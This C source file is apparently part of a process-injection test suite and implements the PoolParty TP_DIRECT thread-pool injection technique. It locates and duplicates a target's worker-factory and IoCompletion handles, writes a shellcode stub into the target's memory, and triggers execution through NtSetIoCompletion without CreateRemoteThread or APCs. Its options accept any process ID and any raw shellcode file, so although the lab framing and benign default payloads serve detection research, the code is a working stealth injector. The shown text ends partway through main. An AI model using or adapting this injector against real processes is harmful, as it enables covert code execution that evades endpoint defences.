/*
 * Technique 10: PoolParty - thread-pool work item injection (TP_DIRECT variant)
 *
 *   OpenProcess(PROCESS_VM_OPERATION | PROCESS_VM_WRITE | PROCESS_VM_READ |
 *               PROCESS_DUP_HANDLE | PROCESS_QUERY_INFORMATION | SYNCHRONIZE)
 *   Enumerate target handles with NtQueryInformationProcess(ProcessHandleInformation)
 *     -> duplicate the target's TpWorkerFactory handle (and query its TP_POOL)
 *     -> duplicate the worker factory's IoCompletion handle
 *   VirtualAllocEx + WriteProcessMemory + VirtualProtectEx:
 *     - executable callback stub + payload shellcode (RW -> RX)
 *     - TP_DIRECT work item (RW) with Callback = stub and a completion marker
 *   NtSetIoCompletion(duplicated IoCompletion, TP_DIRECT*, NULL, 0, 0)
 *     -> the target thread-pool worker dequeues the TP_DIRECT packet and calls
 *        the callback on an existing pool thread.
 *   The stub calls the payload, writes a completion marker, and returns cleanly
 *   to the thread-pool dispatcher. No CreateRemoteThread or APC is used.
 *
 * This is variant 7 of the SafeBreach PoolParty family (TP_DIRECT insertion).
 * TP_DIRECT is the simplest PoolParty work-item structure and does not depend
 * on deep TP_POOL list offsets. It requires a target with an active worker
 * factory / thread pool and a duplicated IoCompletion handle.
 *
 * Test harness options:
 *   --pid <pid>           inject into an existing process instead of spawning a victim
 *   --payload <name>      embedded payload: print_message (default), create_temp_file, exit_error
 *   --shellcode <file>    inject raw shellcode from a file instead of an embedded payload
 *   --victim-wait <ms>    lifetime of the self-spawned victim process (default 20000)
 *   --timeout <ms>        wait for payload completion (default 5000)
 *   --victim-mode <mode>  victim mode for --victim or spawned victim: pool (default)
 *   --iocp-handle <h>     duplicate this target handle as the IoCompletion port
 *   --variant <name>      PoolParty variant: direct (TP_DIRECT, default)
 *   --keep-victim         leave a spawned victim running after the test
 *   --victim              internal mode: run victim for --victim-wait and exit
 */

#define _WIN32_WINNT 0x0601

#include <windows.h>
#include <winternl.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <wchar.h>
#include <stdint.h>
#include <stddef.h>

#include "embedded_shellcodes.h"

#define DEFAULT_VICTIM_WAIT_MS 20000
#define DEFAULT_TIMEOUT_MS      5000
#define SETTLE_MS               200
#define COMPLETION_MARKER       0x59525450UL /* "PTRY" little-endian */
#define MARKER_OFFSET           0x100

#define ProcessHandleInformationClass 51

#ifndef NT_SUCCESS
#define NT_SUCCESS(Status) (((NTSTATUS)(Status)) >= 0)
#endif
#ifndef STATUS_INFO_LENGTH_MISMATCH
#define STATUS_INFO_LENGTH_MISMATCH ((NTSTATUS)0xC0000004L)
#endif
#ifndef STATUS_BUFFER_TOO_SMALL
#define STATUS_BUFFER_TOO_SMALL    ((NTSTATUS)0xC0000023L)
#endif

#define WORKER_FACTORY_QUERY_INFORMATION 0x0008
#define WORKER_FACTORY_SET_INFORMATION   0x0004
#define WORKER_FACTORY_ALL_ACCESS        (STANDARD_RIGHTS_REQUIRED | 0x003F)
#define IO_COMPLETION_MODIFY_STATE       0x0002

typedef struct _PROCESS_HANDLE_TABLE_ENTRY_INFO_LOCAL {
    HANDLE      HandleValue;
    ULONG_PTR   HandleCount;
    ULONG_PTR   PointerCount;
    ACCESS_MASK GrantedAccess;
    ULONG       ObjectTypeIndex;
    ULONG       HandleAttributes;
    ULONG       Reserved;
} PROCESS_HANDLE_TABLE_ENTRY_INFO_LOCAL;

typedef struct _PROCESS_HANDLE_SNAPSHOT_INFORMATION_LOCAL {
    ULONG_PTR NumberOfHandles;
    ULONG_PTR Reserved;
    PROCESS_HANDLE_TABLE_ENTRY_INFO_LOCAL Handles[1];
} PROCESS_HANDLE_SNAPSHOT_INFORMATION_LOCAL;

typedef struct _WORKER_FACTORY_BASIC_INFORMATION_LOCAL {
    LARGE_INTEGER Timeout;
    LARGE_INTEGER RetryTimeout;
    LARGE_INTEGER IdleTimeout;
    BOOLEAN       Paused;
    BOOLEAN       TimerSet;
    BOOLEAN       QueuedToExWorker;
    BOOLEAN       MayCreate;
    BOOLEAN       CreateInProgress;
    BOOLEAN       InsertedIntoQueue;
    BOOLEAN       Shutdown;
    ULONG         BindingCount;
    ULONG         ThreadMinimum;
    ULONG         ThreadMaximum;
    ULONG         PendingWorkerCount;
    ULONG         WaitingWorkerCount;
    ULONG         TotalWorkerCount;
    ULONG         ReleaseCount;
    LONGLONG      InfiniteWaitGoal;
    PVOID         StartRoutine;
    PVOID         StartParameter;
    HANDLE        ProcessId;
    SIZE_T        StackReserve;
    SIZE_T        StackCommit;
    NTSTATUS      LastThreadCreationStatus;
} WORKER_FACTORY_BASIC_INFORMATION_LOCAL;

/* TP_DIRECT layout (x64, Windows 10/11 thread-pool internals). */
typedef struct _TP_TASK_CALLBACKS_LOCAL {
    PVOID ExecuteCallback;
    PVOID Unposted;
} TP_TASK_CALLBACKS_LOCAL;

typedef struct _TP_TASK_LOCAL {
    TP_TASK_CALLBACKS_LOCAL *Callbacks;
    UINT32 NumaNode;
    UINT8  IdealProcessor;
    UINT8  Padding[3];
    LIST_ENTRY ListEntry;
} TP_TASK_LOCAL;

typedef struct _TP_DIRECT_LOCAL {
    TP_TASK_LOCAL Task;
    UINT64        Lock;
    LIST_ENTRY    IoCompletionInformationList;
    PVOID         Callback;
    UINT32        NumaNode;
    UINT8         IdealProcessor;
    UINT8         Padding[3];
} TP_DIRECT_LOCAL;

typedef char tp_direct_size_check[(sizeof(TP_DIRECT_LOCAL) == 72) ? 1 : -1];

typedef NTSTATUS (NTAPI *pNtQueryInformationProcess)(
    HANDLE ProcessHandle, PROCESSINFOCLASS ProcessInformationClass,
    PVOID ProcessInformation, ULONG ProcessInformationLength,
    PULONG ReturnLength);
typedef NTSTATUS (NTAPI *pNtQueryObject)(
    HANDLE Handle, OBJECT_INFORMATION_CLASS ObjectInformationClass,
    PVOID ObjectInformation, ULONG ObjectInformationLength,
    PULONG ReturnLength);
typedef NTSTATUS (NTAPI *pNtSetIoCompletion)(
    HANDLE IoCompletionHandle, PVOID KeyContext, PVOID ApcContext,
    NTSTATUS IoStatus, ULONG_PTR IoStatusInformation);
typedef NTSTATUS (NTAPI *pNtQueryInformationWorkerFactory)(
    HANDLE WorkerFactoryHandle, ULONG WorkerFactoryInformationClass,
    PVOID WorkerFactoryInformation, ULONG WorkerFactoryInformationLength,
    PULONG ReturnLength);

typedef enum {
    VICTIM_MODE_POOL = 0
} VictimMode;

typedef struct {
    const char    *name;
    const BYTE    *data;
    DWORD          size;
} Payload;

static const Payload EMBEDDED_PAYLOADS[] = {
    { "print_message",    embed_print_message,    embed_print_message_len    },
    { "create_temp_file", embed_create_temp_file, embed_create_temp_file_len },
    { "exit_error",       embed_exit_error,       embed_exit_error_len       },
};

static const char *g_prog = "app.exe";
static pNtQueryInformationProcess g_pNtQueryInformationProcess = NULL;
static pNtQueryObject g_pNtQueryObject = NULL;
static pNtSetIoCompletion g_pNtSetIoCompletion = NULL;
static pNtQueryInformationWorkerFactory g_pNtQueryInformationWorkerFactory = NULL;

static void usage(void)
{
    fprintf(stderr,
        "usage: %s [--pid PID] [--payload print_message|create_temp_file|exit_error]\n"
        "       %*s [--shellcode FILE] [--victim-wait MS] [--timeout MS]\n"
        "       %*s [--variant direct] [--iocp-handle HANDLE] [--victim-mode pool]\n"
        "       %*s [--keep-victim]\n"
        "\n"
        "mechanism:\n"
        "  PoolParty variant 7 (TP_DIRECT insertion): enumerate target handles,\n"
        "  duplicate the worker factory / IoCompletion handle, stage a callback stub\n"
        "  plus shellcode in remote memory, and queue a crafted TP_DIRECT work item\n"
        "  with NtSetIoCompletion. An existing target thread-pool worker dequeues the\n"
        "  packet and calls the stub/payload on the pool thread. The stub writes a\n"
        "  completion marker and returns cleanly. No CreateRemoteThread or APC.\n"
        "preconditions:\n"
        "  same-user running x64 process with access rights PROCESS_VM_OPERATION |\n"
        "  PROCESS_VM_WRITE | PROCESS_VM_READ | PROCESS_DUP_HANDLE |\n"
        "  PROCESS_QUERY_INFORMATION | SYNCHRONIZE. The target must have an active\n"
        "  thread pool / TpWorkerFactory with a waiting worker and an IoCompletion\n"
        "  handle usable by NtSetIoCompletion. The injector discovers and duplicates\n"
        "  those handles (--iocp-handle HANDLE forces a specific target handle value),\n"
        "  validates their object types, and fails cleanly if no suitable handle or\n"
        "  waiting pool worker exists. Structure offsets are fixed for x64 Windows\n"
        "  10/11 (TP_DIRECT size 72; TP_POOL.CompletionPort probe at +0x40 is only a\n"
        "  selection hint and falls back to the first IoCompletion handle).\n"
        "lab victim (test harness only, not a generic real target):\n"
        "  --victim-mode pool (default) creates a process thread pool with one worker,\n"
        "  a periodic no-op timer and a threadpool wait on an unsignaled event so a\n"
        "  worker stays active/waiting on the worker factory. This implements the\n"
        "  required pool precondition solely for deterministic lab tests.\n"
        "real target selection:\n"
        "  --pid PID [--iocp-handle HANDLE]. The injector enumerates the target's\n"
        "  handles, locates TpWorkerFactory/IoCompletion objects, validates them with\n"
        "  NtQueryObject, and uses --iocp-handle when supplied. Targets without an\n"
        "  active worker pool, without a duplicable IoCompletion handle, or without a\n"
        "  worker that dequeues the packet fail gracefully on timeout. Use\n"
        "  create_temp_file to verify an existing --pid.\n"
        "cleanup:\n"
        "  after the completion marker the stub has returned to the pool dispatcher;\n"
        "  the injector waits a short settle window, frees the staged shellcode/stub\n"
        "  and TP_DIRECT buffers, and checks that the target remains running. If a\n"
        "  queued packet times out, staged buffers are intentionally left allocated\n"
        "  because a worker may still reference them. Spawned victims are terminated\n"
        "  unless --keep-victim is given.\n",
        g_prog, (int)strlen(g_prog), "",
        (int)strlen(g_prog), "",
        (int)strlen(g_prog), "");
}

static ULONGLONG align_up_u64(ULONGLONG v, ULONGLONG a)
{
    return (v + a - 1) & ~(a - 1);
}

static void load_dynamic_apis(void)
{
    HMODULE h_ntdll = GetModuleHandleW(L"ntdll.dll");
    if (!h_ntdll) {
        return;
    }
    g_pNtQueryInformationProcess =
        (pNtQueryInformationProcess)(void *)GetProcAddress(h_ntdll, "NtQueryInformationProcess");
    g_pNtQueryObject =
        (pNtQueryObject)(void *)GetProcAddress(h_ntdll, "NtQueryObject");
    g_pNtSetIoCompletion =
        (pNtSetIoCompletion)(void *)GetProcAddress(h_ntdll, "NtSetIoCompletion");
    if (!g_pNtSetIoCompletion) {
        g_pNtSetIoCompletion =
            (pNtSetIoCompletion)(void *)GetProcAddress(h_ntdll, "ZwSetIoCompletion");
    }
    g_pNtQueryInformationWorkerFactory =
        (pNtQueryInformationWorkerFactory)(void *)GetProcAddress(h_ntdll, "NtQueryInformationWorkerFactory");
}

/* Duplicate a standard handle so it can be inherited by the victim process. */
static HANDLE duplicate_inheritable(HANDLE h)
{
    HANDLE dup = NULL;
    if (h == NULL || h == INVALID_HANDLE_VALUE) {
        return NULL;
    }
    if (!DuplicateHandle(GetCurrentProcess(), h, GetCurrentProcess(),
                         &dup, 0, TRUE, DUPLICATE_SAME_ACCESS)) {
        return NULL;
    }
    return dup;
}

static const WCHAR *victim_mode_name(VictimMode mode)
{
    (void)mode;
    return L"pool";
}

static BOOL spawn_victim(DWORD wait_ms, VictimMode victim_mode, PROCESS_INFORMATION *pi)
{
    WCHAR exe[MAX_PATH];
    WCHAR cmdline[MAX_PATH + 192];
    STARTUPINFOW si;
    HANDLE h_in  = NULL;
    HANDLE h_out = NULL;
    HANDLE h_err = NULL;
    BOOL use_std = FALSE;
    BOOL ok;

    if (GetModuleFileNameW(NULL, exe, MAX_PATH) == 0) {
        fprintf(stderr, "[-] GetModuleFileNameW failed (error %lu)\n", GetLastError());
        return FALSE;
    }

    swprintf(cmdline, sizeof(cmdline) / sizeof(cmdline[0]),
             L"\"%ls\" --victim --victim-wait %lu --victim-mode %ls",
             exe, (unsigned long)wait_ms, victim_mode_name(victim_mode));

    h_in  = duplicate_inheritable(GetStdHandle(STD_INPUT_HANDLE));
    h_out = duplicate_inheritable(GetStdHandle(STD_OUTPUT_HANDLE));
    h_err = duplicate_inheritable(GetStdHandle(STD_ERROR_HANDLE));
    if (h_in != NULL && h_out != NULL && h_err != NULL) {
        use_std = TRUE;
    }

    ZeroMemory(&si, sizeof(si));
    si.cb = sizeof(si);
    if (use_std) {
        si.dwFlags    = STARTF_USESTDHANDLES;
        si.hStdInput  = h_in;
        si.hStdOutput = h_out;
        si.hStdError  = h_err;
    }

    ZeroMemory(pi, sizeof(*pi));
    ok = CreateProcessW(exe, cmdline, NULL, NULL, TRUE, 0, NULL, NULL, &si, pi);
    if (!ok) {
        fprintf(stderr, "[-] CreateProcessW failed (error %lu)\n", GetLastError());
    }

    if (h_in)  CloseHandle(h_in);
    if (h_out) CloseHandle(h_out);
    if (h_err) CloseHandle(h_err);

    return ok;
}

static VOID CALLBACK victim_pool_timer_cb(PTP_CALLBACK_INSTANCE inst, PVOID ctx, PTP_TIMER timer)
{
    (void)inst;
    (void)ctx;
    (void)timer;
}

static VOID CALLBACK victim_pool_wait_cb(PTP_CALLBACK_INSTANCE inst, PVOID ctx,
                                         PTP_WAIT wait, TP_WAIT_RESULT result)
{
    (void)inst;
    (void)ctx;
    (void)wait;
    (void)result;
}

static int run_victim(DWORD wait_ms, VictimMode mode)
{
    ULONGLONG deadline = GetTickCount64() + (ULONGLONG)wait_ms;
    PTP_POOL pool = NULL;
    PTP_TIMER timer = NULL;
    PTP_WAIT wait = NULL;
    HANDLE event = NULL;
    FILETIME due;
    ULARGE_INTEGER due_value;

    (void)mode;

    pool = CreateThreadpool(NULL);
    if (!pool) {
        fprintf(stderr, "[-] victim CreateThreadpool failed (error %lu)\n", GetLastError());
        return 1;
    }
    if (!SetThreadpoolThreadMinimum(pool, 1)) {
        fprintf(stderr, "[-] victim SetThreadpoolThreadMinimum failed (error %lu)\n",
                GetLastError());
        CloseThreadpool(pool);
        return 1;
    }
    SetThreadpoolThreadMaximum(pool, 2);

    event = CreateEventW(NULL, FALSE, FALSE, NULL);
    if (!event) {
        fprintf(stderr, "[-] victim CreateEventW failed (error %lu)\n", GetLastError());
        CloseThreadpool(pool);
        return 1;
    }

    wait = CreateThreadpoolWait(victim_pool_wait_cb, NULL, NULL);
    timer = CreateThreadpoolTimer(victim_pool_timer_cb, NULL, NULL);
    if (!wait || !timer) {
        fprintf(stderr, "[-] victim CreateThreadpoolWait/Timer failed (error %lu)\n",
                GetLastError());
        if (wait) CloseThreadpoolWait(wait);
        if (timer) CloseThreadpoolTimer(timer);
        CloseHandle(event);
        CloseThreadpool(pool);
        return 1;
    }

    /* Keep a threadpool wait pending (worker waiting on the worker factory) and
     * a periodic timer firing so the pool remains active. */
    SetThreadpoolWait(wait, event, NULL);
    due_value.QuadPart = (ULONGLONG)(-(LONGLONG)2000000LL); /* relative 200 ms */
    due.dwLowDateTime = due_value.LowPart;
    due.dwHighDateTime = due_value.HighPart;
    SetThreadpoolTimer(timer, &due, 200, 0);

    printf("[*] victim mode=pool: thread pool active with 1 worker, periodic timer and wait\n");
    fflush(stdout);

    while (GetTickCount64() < deadline) {
        ULONGLONG now = GetTickCount64();
        ULONGLONG left;
        DWORD slice;
        if (now >= deadline) {
            break;
        }
        left = deadline - now;
        slice = left > 50 ? 50 : (DWORD)left;
        Sleep(slice);
    }

    SetThreadpoolWait(wait, NULL, NULL);
    WaitForThreadpoolWaitCallbacks(wait, TRUE);
    CloseThreadpoolWait(wait);
    SetThreadpoolTimer(timer, NULL, 0, 0);
    WaitForThreadpoolTimerCallbacks(timer, TRUE);
    CloseThreadpoolTimer(timer);
    CloseHandle(event);
    CloseThreadpool(pool);
    return 0;
}

static BYTE *read_file(const char *path, DWORD *size_out)
{
    FILE *f;
    long len;
    BYTE *buf;

    f = fopen(path, "rb");
    if (!f) {
        fprintf(stderr, "[-] cannot open shellcode file '%s'\n", path);
        return NULL;
    }
    if (fseek(f, 0, SEEK_END) != 0) {
        fclose(f);
        fprintf(stderr, "[-] fseek failed on '%s'\n", path);
        return NULL;
    }
    len = ftell(f);
    if (len <= 0) {
        fclose(f);
        fprintf(stderr, "[-] shellcode file '%s' is empty or unreadable\n", path);
        return NULL;
    }
    rewind(f);
    buf = (BYTE *)malloc((size_t)len);
    if (!buf) {
        fclose(f);
        fprintf(stderr, "[-] out of memory reading '%s'\n", path);
        return NULL;
    }
    if (fread(buf, 1, (size_t)len, f) != (size_t)len) {
        fclose(f);
        free(buf);
        fprintf(stderr, "[-] short read on '%s'\n", path);
        return NULL;
    }
    fclose(f);
    *size_out = (DWORD)len;
    return buf;
}

static void emit_bytes(BYTE *buf, size_t *off, const BYTE *bytes, size_t n)
{
    memcpy(buf + *off, bytes, n);
    *off += n;
}

static void emit_u32le(BYTE *buf, size_t *off, DWORD v)
{
    buf[(*off)++] = (BYTE)(v & 0xFF);
    buf[(*off)++] = (BYTE)((v >> 8) & 0xFF);
    buf[(*off)++] = (BYTE)((v >> 16) & 0xFF);
    buf[(*off)++] = (BYTE)((v >> 24) & 0xFF);
}

static void emit_u64le(BYTE *buf, size_t *off, ULONGLONG v)
{
    int i;
    for (i = 0; i < 8; i++) {
        buf[(*off)++] = (BYTE)((v >> (i * 8)) & 0xFF);
    }
}

/* Build the x64 callback stub. The thread-pool dispatcher calls it as a normal
 * x64 function (entry RSP % 16 == 8). It aligns the stack, calls the payload,
 * writes a completion marker to RW memory, and returns cleanly. */
static size_t build_callback_stub(BYTE *buf, ULONGLONG shell_addr,
                                  ULONGLONG marker_addr)
{
    static const BYTE sub_rsp_28[] = { 0x48, 0x83, 0xEC, 0x28 };
    static const BYTE mov_rax[]    = { 0x48, 0xB8 };
    static const BYTE call_rax[]   = { 0xFF, 0xD0 };
    static const BYTE mov_rcx[]    = { 0x48, 0xB9 };
    static const BYTE mov_dword_rcx[] = { 0xC7, 0x01 };
    static const BYTE add_rsp_28[] = { 0x48, 0x83, 0xC4, 0x28 };
    static const BYTE ret_b[]      = { 0xC3 };
    size_t off = 0;

    emit_bytes(buf, &off, sub_rsp_28, sizeof(sub_rsp_28));
    emit_bytes(buf, &off, mov_rax, sizeof(mov_rax));
    emit_u64le(buf, &off, shell_addr);
    emit_bytes(buf, &off, call_rax, sizeof(call_rax));
    emit_bytes(buf, &off, mov_rcx, sizeof(mov_rcx));
    emit_u64le(buf, &off, marker_addr);
    emit_bytes(buf, &off, mov_dword_rcx, sizeof(mov_dword_rcx));
    emit_u32le(buf, &off, COMPLETION_MARKER);
    emit_bytes(buf, &off, add_rsp_28, sizeof(add_rsp_28));
    emit_bytes(buf, &off, ret_b, sizeof(ret_b));
    return off;
}

static BOOL build_temp_file_path(WCHAR *path, size_t cch, DWORD pid)
{
    WCHAR temp_dir[MAX_PATH + 1];
    DWORD n = GetTempPathW(MAX_PATH, temp_dir);
    if (n == 0 || n >= MAX_PATH) {
        return FALSE;
    }
    swprintf(path, cch, L"%ls%lu.txt", temp_dir, (unsigned long)pid);
    return TRUE;
}

static BOOL query_object_type(HANDLE h, WCHAR *type_out, size_t type_cch)
{
    ULONG size = 1024;
    BYTE *buf = NULL;
    NTSTATUS status;
    ULONG tries;

    if (!g_pNtQueryObject || !type_out || type_cch == 0) {
        return FALSE;
    }
    type_out[0] = L'\0';

    for (tries = 0; tries < 4; tries++) {
        ULONG need = 0;
        BYTE *new_buf = (BYTE *)malloc(size);
        if (!new_buf) {
            free(buf);
            return FALSE;
        }
        free(buf);
        buf = new_buf;
        ZeroMemory(buf, size);
        status = g_pNtQueryObject(h, ObjectTypeInformation, buf, size, &need);
        if (NT_SUCCESS(status)) {
            PUBLIC_OBJECT_TYPE_INFORMATION *oti = (PUBLIC_OBJECT_TYPE_INFORMATION *)buf;
            size_t copy = oti->TypeName.Length / sizeof(WCHAR);
            if (copy >= type_cch) {
                copy = type_cch - 1;
            }
            if (oti->TypeName.Buffer && copy > 0) {
                memcpy(type_out, oti->TypeName.Buffer, copy * sizeof(WCHAR));
            }
            type_out[copy] = L'\0';
            free(buf);
            return TRUE;
        }
        if ((status == STATUS_INFO_LENGTH_MISMATCH ||
             status == STATUS_BUFFER_TOO_SMALL) && need > size) {
            size = need + 64;
            continue;
        }
        free(buf);
        return FALSE;
    }
    free(buf);
    return FALSE;
}

static HANDLE duplicate_target_handle(HANDLE h_proc, HANDLE src,
                                      ACCESS_MASK desired_access)
{
    HANDLE dup = NULL;
    if (DuplicateHandle(h_proc, src, GetCurrentProcess(), &dup,
                        desired_access, FALSE, 0)) {
        return dup;
    }
    return NULL;
}

static BOOL query_handle_snapshot(HANDLE h_proc,
                                  PROCESS_HANDLE_SNAPSHOT_INFORMATION_LOCAL **out)
{
    ULONG size = 0x4000;
    BYTE *buf = NULL;
    NTSTATUS status;
    ULONG tries;

    *out = NULL;
    if (!g_pNtQueryInformationProcess) {
        return FALSE;
    }
    for (tries = 0; tries < 8; tries++) {
        ULONG need = 0;
        BYTE *new_buf = (BYTE *)malloc(size);
        if (!new_buf) {
            free(buf);
            return FALSE;
        }
        free(buf);
        buf = new_buf;
        ZeroMemory(buf, size);
        status = g_pNtQueryInformationProcess(h_proc,
                    (PROCESSINFOCLASS)ProcessHandleInformationClass,
                    buf, size, &need);
        if (NT_SUCCESS(status)) {
            *out = (PROCESS_HANDLE_SNAPSHOT_INFORMATION_LOCAL *)buf;
            return TRUE;
        }
        if ((status == STATUS_INFO_LENGTH_MISMATCH ||
             status == STATUS_BUFFER_TOO_SMALL) && need > size) {
            size = need + 0x1000;
            continue;
        }
        free(buf);
        return FALSE;
    }
    free(buf);
    return FALSE;
}

/* Find a target handle by object type. For IoCompletion, a specific target
 * handle value can be requested. Returns a duplicated local handle. */
static HANDLE find_target_handle_by_type(HANDLE h_proc,
                                         const PROCESS_HANDLE_SNAPSHOT_INFORMATION_LOCAL *snap,
                                         const WCHAR *type_name,
                                         HANDLE forced_value,
                                         ACCESS_MASK desired_access,
                                         HANDLE *matched_value_out,
                                         ACCESS_MASK *granted_out)
{
    ULONG_PTR i;
    if (!snap) {
        return NULL;
    }
    for (i = 0; i < snap->NumberOfHandles; i++) {
        const PROCESS_HANDLE_TABLE_ENTRY_INFO_LOCAL *e = &snap->Handles[i];
        HANDLE probe = NULL;
        WCHAR type_buf[128];
        HANDLE result = NULL;
        ACCESS_MASK granted = 0;

        if (forced_value != NULL && e->HandleValue != forced_value) {
            continue;
        }
        if (!DuplicateHandle(h_proc, e->HandleValue, GetCurrentProcess(),
                             &probe, 0, FALSE, DUPLICATE_SAME_ACCESS)) {
            continue;
        }
        if (!query_object_type(probe, type_buf, sizeof(type_buf) / sizeof(WCHAR)) ||
            _wcsicmp(type_buf, type_name) != 0) {
            CloseHandle(probe);
            continue;
        }

        /* Try to obtain the desired access mask; fall back to the access of
         * the duplicated source handle if the target handle has less access. */
        result = duplicate_target_handle(h_proc, e->HandleValue, desired_access);
        if (result) {
            CloseHandle(probe);
            granted = desired_access;
        } else {
            result = probe;
            granted = e->GrantedAccess;
        }
        if (matched_value_out) {
            *matched_value_out = e->HandleValue;
        }
        if (granted_out) {
            *granted_out = granted;
        }
        return result;
    }
    return NULL;
}

static HANDLE find_target_handle_in_snapshot(HANDLE h_proc,
                                             const PROCESS_HANDLE_SNAPSHOT_INFORMATION_LOCAL *snap,
                                             HANDLE handle_value,
                                             const WCHAR *type_name,
                                             ACCESS_MASK desired_access,
                                             ACCESS_MASK *granted_out)
{
    ULONG_PTR i;
    if (!snap || handle_value == NULL) {
        return NULL;
    }
    for (i = 0; i < snap->NumberOfHandles; i++) {
        const PROCESS_HANDLE_TABLE_ENTRY_INFO_LOCAL *e = &snap->Handles[i];
        HANDLE probe = NULL;
        WCHAR type_buf[128];
        HANDLE result;
        if (e->HandleValue != handle_value) {
            continue;
        }
        if (!DuplicateHandle(h_proc, e->HandleValue, GetCurrentProcess(),
                             &probe, 0, FALSE, DUPLICATE_SAME_ACCESS)) {
            return NULL;
        }
        if (!query_object_type(probe, type_buf, sizeof(type_buf) / sizeof(WCHAR)) ||
            _wcsicmp(type_buf, type_name) != 0) {
            CloseHandle(probe);
            return NULL;
        }
        result = duplicate_target_handle(h_proc, e->HandleValue, desired_access);
        if (result) {
            CloseHandle(probe);
            if (granted_out) *granted_out = desired_access;
            return result;
        }
        if (granted_out) *granted_out = e->GrantedAccess;
        return probe;
    }
    return NULL;
}

/* Optional hint: query the worker factory's TP_POOL and read its CompletionPort
 * handle value (TP_POOL offset +0x40 on the tested x64 Windows layout). */
static HANDLE probe_worker_factory_completion_port(HANDLE h_proc,
                                                   HANDLE h_worker_factory,
                                                   const PROCESS_HANDLE_SNAPSHOT_INFORMATION_LOCAL *snap,
                                                   HANDLE *matched_value_out)
{
    WORKER_FACTORY_BASIC_INFORMATION_LOCAL info;
    NTSTATUS status;
    ULONG_PTR pool_addr = 0;
    HANDLE completion_port = NULL;
    SIZE_T rd = 0;

    if (!g_pNtQueryInformationWorkerFactory || !h_worker_factory) {
        return NULL;
    }
    ZeroMemory(&info, sizeof(info));
    status = g_pNtQueryInformationWorkerFactory(h_worker_factory, 7,
                                                &info, sizeof(info), NULL);
    if (!NT_SUCCESS(status)) {
        printf("[*] NtQueryInformationWorkerFactory failed (status 0x%08lx); "
               "using handle scan only\n", (unsigned long)status);
        return NULL;
    }
    pool_addr = (ULONG_PTR)info.StartParameter;
    printf("[+] worker factory: threads min=%lu max=%lu total=%lu waiting=%lu "
           "start=0x%p start_parameter(TP_POOL)=0x%p\n",
           (unsigned long)info.ThreadMinimum, (unsigned long)info.ThreadMaximum,
           (unsigned long)info.TotalWorkerCount, (unsigned long)info.WaitingWorkerCount,
           info.StartRoutine, info.StartParameter);
    if (!pool_addr) {
        return NULL;
    }
    if (ReadProcessMemory(h_proc, (LPCVOID)(pool_addr + 0x40),
                          &completion_port, sizeof(completion_port), &rd) &&
        rd == sizeof(completion_port) && completion_port != NULL) {
        HANDLE h = find_target_handle_in_snapshot(h_proc, snap, completion_port,
                                                  L"IoCompletion",
                                                  IO_COMPLETION_ALL_ACCESS, NULL);
        if (h) {
            printf("[+] TP_POOL.CompletionPort at TP_POOL+0x40 is target handle 0x%p "
                   "(validated IoCompletion)\n", completion_port);
            if (matched_value_out) {
                *matched_value_out = completion_port;
            }
            return h;
        }
        printf("[*] TP_POOL+0x40 value 0x%p is not a live IoCompletion handle; "
               "falling back to handle scan\n", completion_port);
    }
    return NULL;
}

static BOOL wait_for_marker_or_exit(HANDLE h_proc, LPVOID remote_marker,
                                    DWORD timeout_ms, int *process_exited_out,
                                    DWORD *process_code_out)
{
    ULONGLONG deadline = GetTickCount64() + (ULONGLONG)timeout_ms;

    for (;;) {
        DWORD marker = 0;
        SIZE_T rd = 0;
        if (ReadProcessMemory(h_proc, remote_marker, &marker, sizeof(marker), &rd) &&
            rd == sizeof(marker) && marker == COMPLETION_MARKER) {
            return TRUE;
        }
        if (WaitForSingleObject(h_proc, 0) == WAIT_OBJECT_0) {
            *process_exited_out = 1;
            GetExitCodeProcess(h_proc, process_code_out);
            return FALSE;
        }
        if (GetTickCount64() >= deadline) {
            return FALSE;
        }
        Sleep(10);
    }
}

int main(int argc, char **argv)
{
    DWORD target_pid    = 0;
    DWORD victim_wait   = DEFAULT_VICTIM_WAIT_MS;
    DWORD timeout_ms    = DEFAULT_TIMEOUT_MS;
    const char *payload_name = "print_message";
    const char *shellcode_path = NULL;
    const char *variant_name = "direct";
    HANDLE forced_iocp_handle = NULL;
    int keep_victim = 0;
    int victim_mode_arg = 0;
    VictimMode victim_mode = VICTIM_MODE_POOL;

    const BYTE *sc = NULL;
    DWORD sc_size = 0;
    const char *sc_source = NULL;
    int sc_owned = 0;
    const char *result_check = NULL;

    PROCESS_INFORMATION pi;
    BOOL spawned = FALSE;

    HANDLE h_proc = NULL;
    PROCESS_HANDLE_SNAPSHOT_INFORMATION_LOCAL *snap = NULL;
    HANDLE h_worker_factory = NULL;
    HANDLE h_iocp = NULL;
    HANDLE matched_worker_factory = NULL;
    HANDLE matched_iocp = NULL;
    ACCESS_MASK iocp_granted = 0;

    LPVOID exec_buf = NULL;
    SIZE_T exec_buf_size = 0;
    LPVOID direct_buf = NULL;
    SIZE_T direct_buf_size = 0x1000;
    LPVOID marker_addr = NULL;
    LPVOID shell_addr = NULL;
    LPVOID stub_addr = NULL;
    BYTE stub[64];
    size_t stub_len = 0;
    TP_DIRECT_LOCAL direct;
    BYTE *staged = NULL;
    SIZE_T staged_size = 0;
    SIZE_T written = 0;

    int packet_queued = 0;
    int marker_seen = 0;
    int process_exited = 0;
    DWORD process_code = 0;
    DWORD wait_res = 0;
    int rc = 1;
    int i;

    ZeroMemory(&pi, sizeof(pi));
    ZeroMemory(&direct, sizeof(direct));

    for (i = 1; i < argc; i++) {
        if (strcmp(argv[i], "--victim") == 0) {
            victim_mode_arg = 1;
        } else if (strcmp(argv[i], "--victim-wait") == 0 && i + 1 < argc) {
            victim_wait = (DWORD)strtoul(argv[++i], NULL, 0);
        } else if (strcmp(argv[i], "--victim-mode") == 0 && i + 1 < argc) {
            const char *m = argv[++i];
            if (strcmp(m, "pool") == 0) {
                victim_mode = VICTIM_MODE_POOL;
            } else {
                fprintf(stderr, "[-] unknown victim mode '%s' (try pool)\n", m);
                return 2;
            }
        } else if (strcmp(argv[i], "--pid") == 0 && i + 1 < argc) {
            target_pid = (DWORD)strtoul(argv[++i], NULL, 0);
        } else if (strcmp(argv[i], "--payload") == 0 && i + 1 < argc) {
            payload_name = argv[++i];
        } else if (strcmp(argv[i], "--shellcode") == 0 && i + 1 < argc) {
            shellcode_path = argv[++i];
        } else if (strcmp(argv[i], "--timeout") == 0 && i + 1 < argc) {
            timeout_ms = (DWORD)strtoul(argv[++i], NULL, 0);
        } else if (strcmp(argv[i], "--variant") == 0 && i + 1 < argc) {
            variant_name = argv[++i];
        } else if (strcmp(argv[i], "--iocp-handle") == 0 && i + 1 < argc) {
